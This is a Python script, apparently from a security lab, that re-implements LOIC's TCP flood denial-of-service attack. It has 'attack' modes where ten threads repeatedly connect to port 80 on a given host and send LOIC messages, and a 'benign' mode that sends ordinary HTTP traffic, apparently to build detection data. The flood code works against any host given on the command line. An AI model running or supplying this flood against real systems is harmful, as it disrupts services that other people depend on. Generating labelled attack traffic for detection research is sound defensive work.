#!/usr/bin/env python3
"""LOIC TCP flood re-implementation for a cyberlab mission (issue #91, T1498.001).

Follows NewEraCracker/LOIC src/XXPFlooder.cs (Protocol.TCP branch): each worker
thread connects (NoDelay) and sends ASCII(Data + RandomString() if random) in a
loop, sleeping Delay+1 ms between sends; a send error ends the inner loop and
the outer loop reconnects. Defaults from src/frmMain.Designer.cs: message
"U dun goofed", port 80, 10 threads. Functions.RandomString: 6 letters A-Z.

Modes: attack (default message), attack-custom (custom message + random
letters), benign (ordinary HTTP incl. POST bodies sent in their own segment).
Stdlib only; targets the lab victim only.
"""
import random, socket, sys, threading, time

HOST, MODE = sys.argv[1], sys.argv[2]
time.sleep(2)
IP = socket.gethostbyname(HOST)
PORT, THREADS, SENDS, DELAY_MS = 80, 10, 150, 0
rnd = random.Random(91)
lock = threading.Lock()

def random_string(n=6):
    with lock:
        return "".join(chr(int(26 * rnd.random() + 65)) for _ in range(n))

def worker(data, allow_random):
    sent = 0
    while sent < SENDS:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        try:
            s.connect((IP, PORT))
        except OSError:
            s.close(); continue
        try:
            while sent < SENDS:
                s.send((data + (random_string() if allow_random else "")).encode("ascii"))
                sent += 1
                time.sleep((DELAY_MS + 1) / 1000.0)
        except OSError:
            pass
        finally:
            s.close()

def flood(data, allow_random):
    ts = [threading.Thread(target=worker, args=(data, allow_random)) for _ in range(THREADS)]
    for t in ts: t.start()
    for t in ts: t.join()

def read_reply(s):
    data = b""
    while b"\r\n\r\n" not in data:
        chunk = s.recv(4096)
        if not chunk: return data
        data += chunk
    head, _, body = data.partition(b"\r\n\r\n")
    clen = 0
    for line in head.split(b"\r\n"):
        if line.lower().startswith(b"content-length:"): clen = int(line.split(b":")[1])
    while len(body) < clen:
        chunk = s.recv(4096)
        if not chunk: break
        body += chunk
    return head

UA = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
def benign():
    for page in range(3):
        c = socket.create_connection((IP, PORT))
        for path in ["/", "/style.css", "/app.js", "/logo.png", "/news.html"]:
            c.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n\r\n" % (path, HOST, UA)).encode())
            read_reply(c); time.sleep(0.2)
        c.close(); time.sleep(1)
    for i in range(8):
        body = ('{"id": %d, "ok": true}' % i).encode()
        c = socket.create_connection((IP, PORT))
        c.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        # python-requests / http.client send the header block and the body in two writes
        c.send(("POST /api/report HTTP/1.1\r\nHost: %s\r\nUser-Agent: python-requests/2.32.3\r\nAccept: */*\r\nContent-Type: application/json\r\nContent-Length: %d\r\nConnection: keep-alive\r\n\r\n" % (HOST, len(body))).encode())
        time.sleep(0.01)
        c.send(body)
        read_reply(c); c.close(); time.sleep(0.3)
    for i in range(10):
        c = socket.create_connection((IP, PORT))
        c.sendall(("GET /status?i=%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/8.5.0\r\nAccept: */*\r\n\r\n" % (i, HOST)).encode()); read_reply(c); c.close()
        time.sleep(0.2)

if MODE == "attack": flood("U dun goofed", False)
elif MODE == "attack-custom": flood("Anonymous was here", True)
elif MODE == "benign": benign()
else: sys.exit("unknown mode " + MODE)
print("done", MODE)
